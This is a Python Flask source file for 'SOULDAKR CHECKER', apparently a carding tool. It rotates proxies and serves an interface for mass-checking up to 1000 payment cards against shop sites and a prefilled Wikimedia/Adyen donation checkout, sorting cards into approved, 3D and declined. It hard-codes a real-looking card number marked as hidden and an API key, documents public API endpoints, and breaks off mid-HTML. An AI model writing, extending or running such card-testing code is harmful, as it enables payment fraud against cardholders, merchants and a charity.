from flask import Flask, jsonify, render_template_string, request
import requests
from fake_useragent import UserAgent
import uuid
import time
import re
import random
import string
import os
import logging
import json
import asyncio
import threading
import warnings
from typing import Optional, Dict, Tuple

import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
warnings.filterwarnings("ignore", category=urllib3.exceptions.InsecureRequestWarning)

# ==================== JOIN TELEGRAM ====================
# Telegram: https://t.me/souldakr
# DEVELOPER: SOULDAKR
# =======================================================

logging.basicConfig(level=logging.DEBUG)
logger = logging.getLogger(__name__)

app = Flask(__name__)

# ==================== TEST CARD (HIDDEN) ====================
TEST_CARD = "4031630422575208|01|2030|280"

# ==================== PROXY POOL (ROTATIVO + LIMPIEZA EN VIVO) ====================
PROXY_FILE = os.environ.get("PROXY_FILE", "proxies.txt")
_proxy_lock = threading.Lock()
_proxy_index = 0
_PROXY_POOL: list = []
_DEAD_PROXIES: set = set()


def _normalize_proxy(raw: str) -> str:
    raw = (raw or "").strip()
    if not raw or raw.startswith("#"):
        return ""
    if re.match(r'^(https?|socks[45])://', raw, re.I):
        return raw
    parts = raw.split(":")
    if len(parts) == 4:
        host, port, user, pwd = parts
        return f"http://{user}:{pwd}@{host}:{port}"
    if len(parts) == 2:
        return "http://" + raw
    return ""


def _load_proxies(force: bool = False):
    global _PROXY_POOL
    if not os.path.exists(PROXY_FILE):
        if force:
            logger.warning(f"[proxy] file {PROXY_FILE} not found")
        return
    try:
        mtime = os.path.getmtime(PROXY_FILE)
    except OSError:
        return
    with _proxy_lock:
        if not force and getattr(_load_proxies, "_mtime", 0) == mtime and _PROXY_POOL:
            return
        try:
            with open(PROXY_FILE, encoding="utf-8", errors="ignore") as f:
                lines = f.readlines()
        except OSError:
            return
        seen = set()
        pool = []
        for line in lines:
            p = _normalize_proxy(line)
            if p and p not in seen and p not in _DEAD_PROXIES:
                seen.add(p)
                pool.append(p)
        _PROXY_POOL = pool
        _load_proxies._mtime = mtime
        logger.info(f"[proxy] loaded {len(_PROXY_POOL)} proxies (dead={len(_DEAD_PROXIES)})")


def _pick_proxy() -> Optional[str]:
    global _proxy_index
    _load_proxies()
    with _proxy_lock:
        if not _PROXY_POOL:
            _load_proxies(force=True)
            if not _PROXY_POOL:
                return None
        for _ in range(len(_PROXY_POOL)):
            p = _PROXY_POOL[_proxy_index % len(_PROXY_POOL)]
            _proxy_index += 1
            if p not in _DEAD_PROXIES:
                return p
    return None


def _mark_dead(proxy_url: str, reason: str = ""):
    if not proxy_url:
        return
    with _proxy_lock:
        if proxy_url in _DEAD_PROXIES:
            return
        _DEAD_PROXIES.add(proxy_url)
        try:
            if os.path.exists(PROXY_FILE):
                with open(PROXY_FILE, encoding="utf-8", errors="ignore") as f:
                    lines = [l.strip() for l in f if l.strip()]
                alive = [l for l in lines if _normalize_proxy(l) != proxy_url]
                with open(PROXY_FILE, "w", encoding="utf-8") as f:
                    for l in alive:
                        f.write(l + "\n")
        except Exception as e:
            logger.warning(f"[proxy] reescribir {PROXY_FILE}: {e}")
    logger.warning(f"[proxy] DEAD {proxy_url[:60]} | {reason}")


def _parse_proxy_for_playwright(proxy_url: str) -> Optional[Dict]:
    info = parse_proxy_format(proxy_url)
    if not info:
        return None
    m = re.match(
        r'^(https?|socks[45])://(?:([^:@]+):([^@]+)@)?([^:/]+):(\d+)/?$',
        proxy_url.strip(), re.IGNORECASE
    )
    if not m:
        return None
    scheme, user, pwd, host, port = m.groups()
    obj = {"server": f"{scheme.lower()}://{host}:{port}"}
    if user:
        obj["username"] = user
        obj["password"] = pwd or ""
    return obj


# ==================== HTML TEMPLATE - متجاوب مع كل الأجهزة ====================
HTML_TEMPLATE = r"""
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=yes">
    <title>SOULDAKR CHECKER | Advanced Payment Gateway</title>
    <link href="https://fonts.googleapis.com/css2?family=Space+Grotesk:wght@300;400;500;600;700&display=swap" rel="stylesheet">
    <link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.4.0/css/all.min.css">
    <style>
        * {
            margin: 0;
            padding: 0;
            box-sizing: border-box;
        }
        
        body {
            font-family: 'Space Grotesk', sans-serif;
            background: #0a0a0f;
            color: #fff;
            overflow-x: hidden;
            position: relative;
            min-height: 100vh;
        }
        
        .cyber-grid {
            position: fixed;
            top: 0;
            left: 0;
            width: 100%;
            height: 100%;
            background-image: 
                linear-gradient(rgba(0, 191, 255, 0.03) 1px, transparent 1px),
                linear-gradient(90deg, rgba(0, 191, 255, 0.03) 1px, transparent 1px);
            background-size: 50px 50px;
            z-index: -1;
            animation: gridMove 20s linear infinite;
        }
        
        @keyframes gridMove {
            0% { transform: translate(0, 0); }
            100% { transform: translate(50px, 50px); }
        }
        
        .neon-circle {
            position: fixed;
            width: min(300px, 50vw);
            height: min(300px, 50vw);
            border-radius: 50%;
            background: radial-gradient(circle at center, rgba(0, 191, 255, 0.15), transparent 70%);
            top: -150px;
            right: -150px;
            z-index: -1;
            filter: blur(60px);
        }
        
        .neon-circle-2 {
            position: fixed;
            width: min(400px, 70vw);
            height: min(400px, 70vw);
            border-radius: 50%;
            background: radial-gradient(circle at center, rgba(0, 255, 255, 0.1), transparent 70%);
            bottom: -200px;
            left: -200px;
            z-index: -1;
            filter: blur(80px);
        }
        
        .container {
            width: 100%;
            max-width: 1400px;
            margin: 0 auto;
            padding: clamp(10px, 3vw, 20px);
            position: relative;
            z-index: 10;
        }
        
        .cyber-header {
            display: flex;
            justify-content: space-between;
            align-items: center;
            padding: clamp(20px, 4vw, 30px) 0;
            border-bottom: 1px solid rgba(0, 191, 255, 0.3);
            margin-bottom: clamp(20px, 4vw, 40px);
            flex-wrap: wrap;
            gap: 15px;
        }
        
        .logo-container {
            display: flex;
            align-items: center;
            gap: clamp(10px, 2vw, 15px);
            flex-wrap: wrap;
        }
        
        .logo-glow {
            font-size: clamp(1.8rem, 6vw, 2.8rem);
            font-weight: 700;
            background: linear-gradient(45deg, #00BFFF, #1E90FF, #4169E1);
            -webkit-background-clip: text;
            -webkit-text-fill-color: transparent;
            text-shadow: 0 0 30px rgba(0, 191, 255, 0.5);
            letter-spacing: 2px;
        }
        
        .badge-neon {
            background: rgba(0, 191, 255, 0.1);
            border: 1px solid #00BFFF;
            color: #00BFFF;
            padding: clamp(3px, 1vw, 5px) clamp(10px, 2vw, 15px);
            border-radius: 30px;
            font-size: clamp(0.7rem, 2vw, 0.8rem);
            font-weight: 600;
            letter-spacing: 1px;
        }
        
        .status-panel {
            display: flex;
            gap: clamp(10px, 2vw, 20px);
            background: rgba(10, 10, 20, 0.7);
            backdrop-filter: blur(10px);
            border: 1px solid rgba(0, 191, 255, 0.2);
            border-radius: 50px;
            padding: clamp(8px, 2vw, 12px) clamp(15px, 3vw, 25px);
            flex-wrap: wrap;
        }
        
        .status-item {
            display: flex;
            align-items: center;
            gap: 8px;
            font-size: clamp(0.8rem, 2vw, 0.9rem);
        }
        
        .status-dot {
            width: clamp(8px, 2vw, 10px);
            height: clamp(8px, 2vw, 10px);
            border-radius: 50%;
            background: #00ff00;
            box-shadow: 0 0 15px #00ff00;
            animation: pulse 2s infinite;
        }
        
        @keyframes pulse {
            0%, 100% { opacity: 1; }
            50% { opacity: 0.5; }
        }
        
        .cyber-tabs {
            display: flex;
            gap: 5px;
            background: rgba(20, 20, 30, 0.7);
            backdrop-filter: blur(10px);
            border: 1px solid rgba(0, 191, 255, 0.1);
            border-radius: 15px;
            padding: 5px;
            margin-bottom: clamp(20px, 4vw, 40px);
            flex-wrap: wrap;
        }
        
        .cyber-tab {
            flex: 1 1 auto;
            min-width: 120px;
            padding: clamp(10px, 2vw, 15px);
            text-align: center;
            border-radius: 12px;
            cursor: pointer;
            font-weight: 600;
            transition: all 0.3s;
            color: #888;
            display: flex;
            align-items: center;
            justify-content: center;
            gap: 8px;
            font-size: clamp(0.8rem, 2vw, 1rem);
        }
        
        .cyber-tab i {
            font-size: clamp(1rem, 2.5vw, 1.2rem);
        }
        
        .cyber-tab.active {
            background: linear-gradient(135deg, #00BFFF, #1E90FF);
            color: #0a0a0f;
            box-shadow: 0 10px 30px rgba(0, 191, 255, 0.3);
        }
        
        .nova-card {
            background: rgba(15, 15, 25, 0.8);
            backdrop-filter: blur(20px);
            border: 1px solid rgba(0, 191, 255, 0.2);
            border-radius: clamp(20px, 4vw, 30px);
            padding: clamp(20px, 4vw, 40px);
            margin-bottom: 30px;
            position: relative;
            overflow: hidden;
        }
        
        .nova-card::before {
            content: '';
            position: absolute;
            top: 0;
            left: -100%;
            width: 100%;
            height: 100%;
            background: linear-gradient(90deg, transparent, rgba(0, 191, 255, 0.1), transparent);
            transition: 0.8s;
        }
        
        .nova-card:hover::before {
            left: 100%;
        }
        
        .card-header {
            display: flex;
            justify-content: space-between;
            align-items: center;
            margin-bottom: clamp(20px, 3vw, 30px);
            flex-wrap: wrap;
            gap: 15px;
        }
        
        .card-header h3 {
            font-size: clamp(1.2rem, 4vw, 1.8rem);
            font-weight: 600;
            background: linear-gradient(135deg, #fff, #00BFFF);
            -webkit-background-clip: text;
            -webkit-text-fill-color: transparent;
        }
        
        .card-badge {
            background: rgba(0, 191, 255, 0.2);
            border: 1px solid #00BFFF;
            color: #00BFFF;
            padding: clamp(5px, 1.5vw, 8px) clamp(15px, 3vw, 20px);
            border-radius: 30px;
            font-size: clamp(0.8rem, 2vw, 0.9rem);
        }
        
        .cyber-input-group {
            margin-bottom: clamp(15px, 3vw, 25px);
        }
        
        .cyber-input-group label {
            display: block;
            margin-bottom: 10px;
            color: #00BFFF;
            font-weight: 500;
            letter-spacing: 1px;
            font-size: clamp(0.8rem, 2vw, 0.9rem);
        }
        
        .cyber-input {
            width: 100%;
            padding: clamp(12px, 2.5vw, 18px) clamp(15px, 3vw, 20px);
            background: rgba(10, 10, 20, 0.6);
            border: 1px solid rgba(0, 191, 255, 0.3);
            border-radius: 15px;
            color: #fff;
            font-family: 'Space Grotesk', sans-serif;
            font-size: clamp(0.9rem, 2vw, 1rem);
            transition: all 0.3s;
        }
        
        .cyber-input:focus {
            outline: none;
            border-color: #00BFFF;
            box-shadow: 0 0 30px rgba(0, 191, 255, 0.2);
            background: rgba(20, 20, 30, 0.8);
        }
        
        .cyber-textarea {
            min-height: 150px;
            resize: vertical;
        }
        
        .cyber-btn {
            padding: clamp(12px, 2.5vw, 16px) clamp(20px, 4vw, 35px);
            border: none;
            border-radius: 15px;
            font-weight: 600;
            font-size: clamp(0.9rem, 2vw, 1rem);
            cursor: pointer;
            transition: all 0.3s;
            font-family: 'Space Grotesk', sans-serif;
            display: inline-flex;
            align-items: center;
            justify-content: center;
            gap: 12px;
            position: relative;
            overflow: hidden;
            width: fit-content;
        }
        
        .cyber-btn-primary {
            background: linear-gradient(135deg, #00BFFF, #1E90FF);
            color: #0a0a0f;
            box-shadow: 0 10px 30px rgba(0, 191, 255, 0.3);
        }
        
        .cyber-btn-primary:hover {
            transform: translateY(-3px);
            box-shadow: 0 20px 40px rgba(0, 191, 255, 0.4);
        }
        
        .cyber-btn-secondary {
            background: transparent;
            border: 1px solid #00BFFF;
            color: #00BFFF;
        }
        
        .cyber-btn-secondary:hover {
            background: rgba(0, 191, 255, 0.1);
            box-shadow: 0 10px 30px rgba(0, 191, 255, 0.2);
        }
        
        .cyber-btn-danger {
            background: rgba(255, 0, 0, 0.2);
            border: 1px solid #ff0000;
            color: #ff0000;
        }
        
        .cyber-btn-danger:hover {
            background: rgba(255, 0, 0, 0.3);
        }
        
        .button-group {
            display: flex;
            gap: 15px;
            flex-wrap: wrap;
        }
        
        .proxy-panel {
            background: rgba(0, 0, 0, 0.4);
            border-radius: 20px;
            padding: clamp(15px, 3vw, 25px);
            margin: 20px 0;
            border: 1px solid rgba(0, 191, 255, 0.2);
        }
        
        .proxy-stats {
            display: grid;
            grid-template-columns: repeat(auto-fit, minmax(120px, 1fr));
            gap: clamp(10px, 2vw, 20px);
            margin: 20px 0;
        }
        
        .proxy-stat {
            background: rgba(10, 10, 20, 0.6);
            border-radius: 15px;
            padding: clamp(12px, 2.5vw, 20px);
            text-align: center;
            border: 1px solid rgba(0, 191, 255, 0.2);
        }
        
        .proxy-stat-value {
            font-size: clamp(1.2rem, 4vw, 2rem);
            font-weight: 700;
            color: #00BFFF;
            margin-bottom: 5px;
        }
        
        .proxy-stat-label {
            color: #888;
            font-size: clamp(0.7rem, 1.8vw, 0.9rem);
        }
        
        .proxy-list {
            max-height: 200px;
            overflow-y: auto;
            margin: 15px 0;
        }
        
        .proxy-item {
            background: rgba(0, 191, 255, 0.1);
            border: 1px solid rgba(0, 191, 255, 0.2);
            border-radius: 10px;
            padding: 12px 15px;
            margin-bottom: 8px;
            display: flex;
            justify-content: space-between;
            align-items: center;
            flex-wrap: wrap;
            gap: 10px;
            font-size: clamp(0.8rem, 2vw, 0.9rem);
        }
        
        .proxy-item.working {
            border-left: 5px solid #00ff00;
        }
        
        .proxy-item.dead {
            border-left: 5px solid #ff0000;
            opacity: 0.5;
        }
        
        .proxy-status-badge {
            padding: 5px 12px;
            border-radius: 20px;
            font-size: 0.8rem;
            font-weight: 600;
        }
        
        .badge-working {
            background: rgba(0, 255, 0, 0.2);
            color: #00ff00;
            border: 1px solid #00ff00;
        }
        
        .badge-dead {
            background: rgba(255, 0, 0, 0.2);
            color: #ff0000;
            border: 1px solid #ff0000;
        }
        
        /* ==================== أنماط المربعات ==================== */
        .results-container {
            display: flex;
            flex-direction: column;
            gap: 20px;
            margin-top: 30px;
        }
        
        .result-box {
            background: rgba(10, 10, 20, 0.6);
            border-radius: 15px;
            border: 1px solid;
            overflow: hidden;
            width: 100%;
        }
        
        .result-box.approved-box {
            border-color: #00ff00;
            box-shadow: 0 0 20px rgba(0, 255, 0, 0.2);
        }
        
        .result-box.declined-box {
            border-color: #ff0000;
            box-shadow: 0 0 20px rgba(255, 0, 0, 0.2);
        }
        
        .result-box.threed-box {
            border-color: #00BFFF;
            box-shadow: 0 0 20px rgba(0, 191, 255, 0.2);
        }
        
        .result-box.working-box {
            border-color: #00ff00;
            box-shadow: 0 0 20px rgba(0, 255, 0, 0.2);
        }
        
        .result-box.dead-box {
            border-color: #ff0000;
            box-shadow: 0 0 20px rgba(255, 0, 0, 0.2);
        }
        
        .box-header {
            display: flex;
            justify-content: space-between;
            align-items: center;
            padding: 12px 15px;
            background: rgba(0, 0, 0, 0.3);
            border-bottom: 1px solid rgba(255, 255, 255, 0.1);
            flex-wrap: wrap;
            gap: 10px;
        }
        
        .box-title {
            display: flex;
            align-items: center;
            gap: 8px;
            font-size: clamp(1rem, 2.5vw, 1.2rem);
            font-weight: 600;
        }
        
        .box-title.approved { color: #00ff00; }
        .box-title.declined { color: #ff0000; }
        .box-title.threed { color: #00BFFF; }
        .box-title.working { color: #00ff00; }
        .box-title.dead { color: #ff0000; }
        
        .box-count {
            background: rgba(255, 255, 255, 0.1);
            padding: 3px 10px;
            border-radius: 20px;
            font-size: 0.9rem;
        }
        
        .copy-box-btn {
            background: transparent;
            border: 1px solid currentColor;
            color: inherit;
            padding: 5px 12px;
            border-radius: 8px;
            cursor: pointer;
            font-size: 0.8rem;
            transition: all 0.3s;
            display: flex;
            align-items: center;
            gap: 5px;
        }
        
        .copy-box-btn:hover {
            background: rgba(255, 255, 255, 0.1);
        }
        
        .box-content {
            padding: 12px 15px;
            max-height: 300px;
            overflow-y: auto;
        }
        
        .box-item {
            background: rgba(0, 0, 0, 0.2);
            border-radius: 8px;
            padding: 10px 12px;
            margin-bottom: 8px;
            border-left: 3px solid;
            font-family: monospace;
            font-size: clamp(0.75rem, 2vw, 0.9rem);
            word-break: break-all;
        }
        
        .box-item.approved-item { border-left-color: #00ff00; }
        .box-item.declined-item { border-left-color: #ff0000; }
        .box-item.threed-item { border-left-color: #00BFFF; }
        
        .item-domain {
            color: #00BFFF;
            margin-bottom: 3px;
        }
        
        .item-response {
            color: #888;
            font-size: 0.8rem;
            margin: 3px 0;
        }
        
        .item-status {
            display: inline-block;
            padding: 2px 8px;
            border-radius: 12px;
            font-size: 0.7rem;
            font-weight: 600;
        }
        
        .item-status.approved {
            background: rgba(0, 255, 0, 0.2);
            color: #00ff00;
        }
        
        .item-status.declined {
            background: rgba(255, 0, 0, 0.2);
            color: #ff0000;
        }
        
        .item-status.threed {
            background: rgba(0, 191, 255, 0.2);
            color: #00BFFF;
        }
        
        .status-message {
            background: rgba(0, 191, 255, 0.1);
            border: 1px solid #00BFFF;
            border-radius: 12px;
            padding: 15px;
            margin: 15px 0;
            text-align: center;
            color: #00BFFF;
            font-size: clamp(0.8rem, 2vw, 0.9rem);
        }
        
        .status-message.error {
            background: rgba(255, 0, 0, 0.1);
            border-color: #ff0000;
            color: #ff0000;
        }
        
        .status-message.success {
            background: rgba(0, 255, 0, 0.1);
            border-color: #00ff00;
            color: #00ff00;
        }
        
        /* ==================== أيقونة تليجرام العائمة ==================== */
        .telegram-float {
            position: fixed;
            bottom: 30px;
            right: 30px;
            z-index: 1000;
        }
        
        .telegram-float a {
            display: flex;
            align-items: center;
            justify-content: center;
            width: 58px;
            height: 58px;
            background: rgba(0, 191, 255, 0.15);
            border: 2px solid #00BFFF;
            border-radius: 50%;
            color: #00BFFF;
            font-size: 30px;
            transition: all 0.3s ease;
            text-decoration: none;
            backdrop-filter: blur(5px);
            box-shadow: 0 4px 15px rgba(0, 191, 255, 0.3);
        }
        
        .telegram-float a:hover {
            background: #00BFFF;
            color: #0a0a0f;
            transform: scale(1.1);
            box-shadow: 0 0 25px rgba(0, 191, 255, 0.6);
        }
        
        .cyber-footer {
            margin-top: 50px;
            padding: 30px 0;
            border-top: 1px solid rgba(0, 191, 255, 0.2);
            text-align: center;
            color: #666;
            font-size: clamp(0.7rem, 2vw, 0.9rem);
        }
        
        @media (max-width: 768px) {
            .cyber-tab {
                min-width: 100%;
            }
            
            .button-group {
                flex-direction: column;
            }
            
            .cyber-btn {
                width: 100%;
                justify-content: center;
            }
            
            .box-header {
                flex-direction: column;
                align-items: flex-start;
            }
            
            .copy-box-btn {
                width: 100%;
                justify-content: center;
            }
        }
        
        @media (max-width: 480px) {
            .cyber-header {
                flex-direction: column;
                align-items: flex-start;
            }
            
            .status-panel {
                width: 100%;
                justify-content: space-between;
            }
            
            .proxy-stats {
                grid-template-columns: 1fr;
            }
            
            .proxy-item {
                flex-direction: column;
                align-items: flex-start;
            }
        }
    </style>
</head>
<body>
    <div class="cyber-grid"></div>
    <div class="neon-circle"></div>
    <div class="neon-circle-2"></div>
    
    <!-- أيقونة تليجرام عائمة -->
    <div class="telegram-float">
        <a href="https://t.me/souldakr" target="_blank" title="Telegram">
            <i class="fab fa-telegram"></i>
        </a>
    </div>
    
    <div class="container">
        <div class="cyber-header">
            <div class="logo-container">
                <span class="logo-glow">SOULDAKR CHECKER</span>
                <span class="badge-neon">v3.0</span>
            </div>
            <div class="status-panel">
                <div class="status-item">
                    <span class="status-dot"></span>
                    <span>API ONLINE</span>
                </div>
                <div class="status-item">
                    <i class="fas fa-shield-alt" style="color: #00BFFF;"></i>
                    <span>PROXY READY</span>
                </div>
            </div>
        </div>
        
        <!-- تبويبات -->
        <div class="cyber-tabs">
            <div class="cyber-tab" onclick="switchTab('proxy')">
                <i class="fas fa-network-wired"></i>
                PROXY HUB
            </div>
            <div class="cyber-tab" onclick="switchTab('tester')">
                <i class="fas fa-globe"></i>
                SITE TESTER
            </div>
            <div class="cyber-tab active" onclick="switchTab('mass')">
                <i class="fas fa-bolt"></i>
                MASS CHECKER
            </div>
            <div class="cyber-tab" onclick="switchTab('ady')">
                <i class="fas fa-credit-card"></i>
                ADYEN
            </div>
            <div class="cyber-tab" onclick="switchTab('api')">
                <i class="fas fa-code"></i>
                API
            </div>
        </div>
        
        <!-- PROXY HUB -->
        <div id="proxy-tab" class="tab-content" style="display: none;">
            <div class="nova-card">
                <div class="card-header">
                    <h3><i class="fas fa-network-wired"></i> PROXY HUB (MAX 100 PROXIES)</h3>
                </div>
                
                <div class="status-message" id="proxy-status-message">
                    ⚠️ Add and test proxies
                </div>
                
                <div class="cyber-input-group">
                    <label><i class="fas fa-list"></i> PROXY LIST (one per line - MAX 100)</label>
                    <textarea id="proxy-list-input" class="cyber-input cyber-textarea" placeholder="192.168.1.1:8080
user:pass@192.168.1.1:8080
socks5://192.168.1.1:1080"></textarea>
                </div>
                
                <div class="button-group">
                    <button class="cyber-btn cyber-btn-primary" onclick="testAllProxies()">
                        <i class="fas fa-sync-alt"></i>
                        TEST PROXIES
                    </button>
                    <button class="cyber-btn cyber-btn-secondary" onclick="clearProxies()">
                        <i class="fas fa-trash"></i>
                        CLEAR
                    </button>
                </div>
                
                <div class="proxy-panel">
                    <h4 style="margin-bottom: 20px; color: #00BFFF;">PROXY STATISTICS</h4>
                    <div class="proxy-stats">
                        <div class="proxy-stat">
                            <div class="proxy-stat-value" id="total-proxies">0</div>
                            <div class="proxy-stat-label">TOTAL</div>
                        </div>
                        <div class="proxy-stat">
                            <div class="proxy-stat-value" id="working-proxies">0</div>
                            <div class="proxy-stat-label">WORKING</div>
                        </div>
                        <div class="proxy-stat">
                            <div class="proxy-stat-value" id="dead-proxies">0</div>
                            <div class="proxy-stat-label">DEAD</div>
                        </div>
                    </div>
                    
                    <h4 style="margin: 20px 0 10px; color: #00BFFF;">PROXY LIST</h4>
                    <div id="proxy-list-container" class="proxy-list"></div>
                </div>
            </div>
        </div>
        
        <!-- SITE TESTER -->
        <div id="tester-tab" class="tab-content" style="display: none;">
            <div class="nova-card">
                <div class="card-header">
                    <h3><i class="fas fa-globe"></i> SITE TESTER (MAX 50 SITES)</h3>
                    <span class="card-badge">PROXY REQUIRED</span>
                </div>
                
                <div class="status-message" id="tester-status-message">
                    ⚠️ Test proxies first in PROXY HUB
                </div>
                
                <div class="cyber-input-group">
                    <label><i class="fas fa-globe"></i> SITES (max 50, one per line)</label>
                    <textarea id="tester-sites" class="cyber-input cyber-textarea" placeholder="shop1.com
shop2.com
shop3.com"></textarea>
                </div>
                
                <div class="button-group">
                    <button class="cyber-btn cyber-btn-primary" onclick="testSites()">
                        <i class="fas fa-search"></i>
                        TEST SITES
                    </button>
                    <button class="cyber-btn cyber-btn-secondary" onclick="clearTesterResults()">
                        <i class="fas fa-trash"></i>
                        CLEAR
                    </button>
                </div>
                
                <div id="tester-progress" style="margin: 20px 0; display: none;">
                    <div>TESTING SITES... <span id="tester-progress-count">0/0</span></div>
                </div>
                
                <div id="tester-results" class="results-container"></div>
            </div>
        </div>
        
        <!-- MASS CHECKER -->
        <div id="mass-tab" class="tab-content active" style="display: block;">
            <div class="nova-card">
                <div class="card-header">
                    <h3><i class="fas fa-bolt" style="margin-right: 15px;"></i>MASS CHECKER (MAX 1000 CARDS)</h3>
                </div>
                
                <div class="status-message success" id="mass-ready-message" style="display: none;">
                    ✅ Ready to check cards!
                </div>
                
                <div class="status-message error" id="mass-error-message" style="display: none;">
                    ❌ No working resources. Please add proxies and sites first.
                </div>
                
                <div class="cyber-input-group">
                    <label><i class="fas fa-globe"></i> SELECTED SITES (working)</label>
                    <select id="mass-site-select" class="cyber-input" multiple size="3">
                        <option value="">No working sites</option>
                    </select>
                </div>
                
                <div class="cyber-input-group">
                    <label><i class="fas fa-network-wired"></i> SELECTED PROXIES (working)</label>
                    <select id="mass-proxy-select" class="cyber-input" multiple size="3">
                        <option value="">No working proxies</option>
                    </select>
                </div>
                
                <div class="cyber-input-group">
                    <label><i class="fas fa-credit-card"></i> CARDS (one per line - MAX 1000)</label>
                    <textarea id="mass-cards" class="cyber-input cyber-textarea" placeholder="4242424242424242|12|25|123
4000000000000002|12|25|123"></textarea>
                </div>
                
                <div class="button-group">
                    <button class="cyber-btn cyber-btn-primary" onclick="startMassCheck()">
                        <i class="fas fa-play"></i>
                        START MASS CHECK
                    </button>
                    <button class="cyber-btn cyber-btn-secondary" onclick="clearMassResults()">
                        <i class="fas fa-trash"></i>
                        CLEAR
                    </button>
                    <button class="cyber-btn cyber-btn-danger" onclick="stopMassCheck()" id="stop-mass-btn" style="display: none;">
                        <i class="fas fa-stop"></i>
                        STOP
                    </button>
                </div>
                
                <div id="mass-progress" style="margin: 20px 0; display: none;">
                    <div style="display: flex; justify-content: space-between; margin-bottom: 10px; flex-wrap: wrap; gap: 10px;">
                        <span>PROGRESS: <span id="mass-progress-count">0/0</span></span>
                        <span>APPROVED: <span id="mass-approved">0</span> | 3D: <span id="mass-threed">0</span> | DECLINED: <span id="mass-declined">0</span></span>
                    </div>
                    <div style="height: 10px; background: rgba(0,191,255,0.1); border-radius: 5px; overflow: hidden;">
                        <div id="mass-progress-bar" style="height: 100%; width: 0%; background: linear-gradient(90deg, #00BFFF, #1E90FF); transition: width 0.3s;"></div>
                    </div>
                </div>
                
                <div id="mass-status" style="margin: 20px 0; display: none;"></div>
                
                <div id="mass-results" class="results-container"></div>
                
                <div id="mass-continue-container" style="margin-top: 20px; display: none;">
                    <button class="cyber-btn cyber-btn-primary" onclick="continueMassCheck()">
                        <i class="fas fa-play"></i>
                        CONTINUE CHECK
                    </button>
                </div>
            </div>
        </div>
        
        <!-- ADYEN -->
        <div id="ady-tab" class="tab-content" style="display: none;">
            <div class="nova-card">
                <div class="card-header">
                    <h3><i class="fas fa-credit-card"></i> ADYEN / WIKIMEDIA CHECKER</h3>
                </div>
                <div class="status-message" id="ady-status-message">
                    ⚠️ Proxy opcional (directo si no se proporciona)
                </div>
                <div class="cyber-input-group">
                    <label><i class="fas fa-link"></i> WIKIMEDIA CHECKOUT URL</label>
                    <input id="ady-url" class="cyber-input" type="text" value="https://payments.wikimedia.org/index.php?title=Special:AdyenCheckoutGateway&amp;appeal=JimmyQuote&amp;country=US&amp;currency=USD&amp;payment_method=cc&amp;recurring=0&amp;uselang=es-419&amp;amount=1.35&amp;wmf_medium=spontaneous&amp;wmf_campaign=spontaneous&amp;wmf_source=fr-redir.default%7Edefault%7Edefault%7Edefault%7Econtrol.cc&amp;wmf_key=vw_1360%7Evh_643%7EotherAmt_1%7Eptf_1%7Etime_27">
                </div>
                <div class="cyber-input-group">
                    <label><i class="fas fa-credit-card"></i> CARDS (one per line)</label>
                    <textarea id="ady-cards" class="cyber-input cyber-textarea" placeholder="4242424242424242|12|25|123"></textarea>
                </div>
                <div class="button-group">
                    <button class="cyber-btn cyber-btn-primary" onclick="startAdyen()">
                        <i class="fas fa-play"></i> START ADYEN
                    </button>
                    <button class="cyber-btn cyber-btn-secondary" onclick="clearAdyenResults()">
                        <i class="fas fa-trash"></i> CLEAR
                    </button>
                </div>
                <div id="ady-progress" style="margin: 20px 0; display: none;">
                    <div>TESTING ADYEN... <span id="ady-progress-count">0/0</span></div>
                </div>
                <div id="ady-results" class="results-container"></div>
            </div>
        </div>

        <!-- API -->
        <div id="api-tab" class="tab-content" style="display: none;">
            <div class="nova-card">
                <div class="card-header">
                    <h3><i class="fas fa-code"></i> API DOCUMENTATION</h3>
                    <span class="card-badge">SOULDAKR API</span>
                </div>
                
                <div class="result-neon" style="margin-bottom: 20px; padding: 20px; border-radius: 15px; background: rgba(0,0,0,0.3);">
                    <h4 style="color: #00BFFF; margin-bottom: 15px;">MASS CHECK API</h4>
                    <p><strong>Endpoint:</strong> /mass</p>
                    <p><strong>Method:</strong> GET</p>
                    <p><strong>API Key:</strong> souldakr_2026</p>
                    <p><strong>Parameters:</strong></p>
                    <ul style="margin-left: 20px; margin-bottom: 15px;">
                        <li><code>key</code> - API Key (souldakr_2026)</li>
                        <li><code>site</code> - Target domain</li>
                        <li><code>proxy</code> - Proxy (opcional si pool activo)</li>
                        <li><code>cards</code> - Comma-separated cards</li>
                    </ul>
                    <p><strong>Example:</strong></p>
                    <div style="background: rgba(0,0,0,0.4); padding: 15px; border-radius: 10px; font-family: monospace; margin-bottom: 15px; word-break: break-all;">
                        https://souldakr.servepics.com/mass?key=souldakr_2026&amp;site=example.com&amp;proxy=192.168.1.1:8080&amp;cards=424242|12|25|123,400000|12|25|123
                    </div>
                    <button class="copy-btn" style="background: transparent; border: 1px solid #00BFFF; color: #00BFFF; padding: 8px 15px; border-radius: 10px; cursor: pointer; width: fit-content;" onclick="copyToClipboard('https://souldakr.servepics.com/mass?key=souldakr_2026&site=example.com&proxy=192.168.1.1:8080&cards=424242|12|25|123,400000|12|25|123')">
                        <i class="fas fa-copy"></i> COPY
                    </button>
                </div>
                
                <div class="result-neon" style="padding: 20px; border-radius: 15px; background: rgba(0,0,0,0.3);">
                    <h4 style="color: #00BFFF; margin-bottom: 15px;">SITE TESTER API</h4>
                    <p><strong>Endpoint:</strong> /test_sites</p>
                    <p><strong>Method:</strong> GET</p>
                    <p><strong>API Key:</strong> souldakr_2026</p>
                    <p><strong>Parameters:</strong></p>
                    <ul style="margin-left: 20px; margin-bottom: 15px;">
                        <li><code>key</code> - API Key (souldakr_2026)</li>
                        <li><code>proxy</code> - Proxy (opcional si pool activo)</li>
                        <li><code>sites</code> - Comma-separated sites (max 50)</li>
                    </ul>
                    <p><strong>Example:</strong></p>
                    <div style="background: rgba(0,0,0,0.4); padding: 15px; border-radius: 10px; font-family: monospace; margin-bottom: 15px; word-break: break-all;">
                        https://souldakr.servepics.com/test_sites?key=souldakr_2026&amp;proxy=192.168.1.1:8080&amp;sites=shop1.com,shop2.com
                    </div>
                    <button class="copy-btn" style="background: transparent; border: 1px solid #00BFFF; color: #00BFFF; padding: 8px 15px; border-radius: 10px; cursor: pointer; width: fit-content;" onclick="copyToClipboard('https://souldakr.servepics.com/test_sites?key=souldakr_2026&proxy=192.168.1.1:8080&sites=shop1.com,shop2.com')">
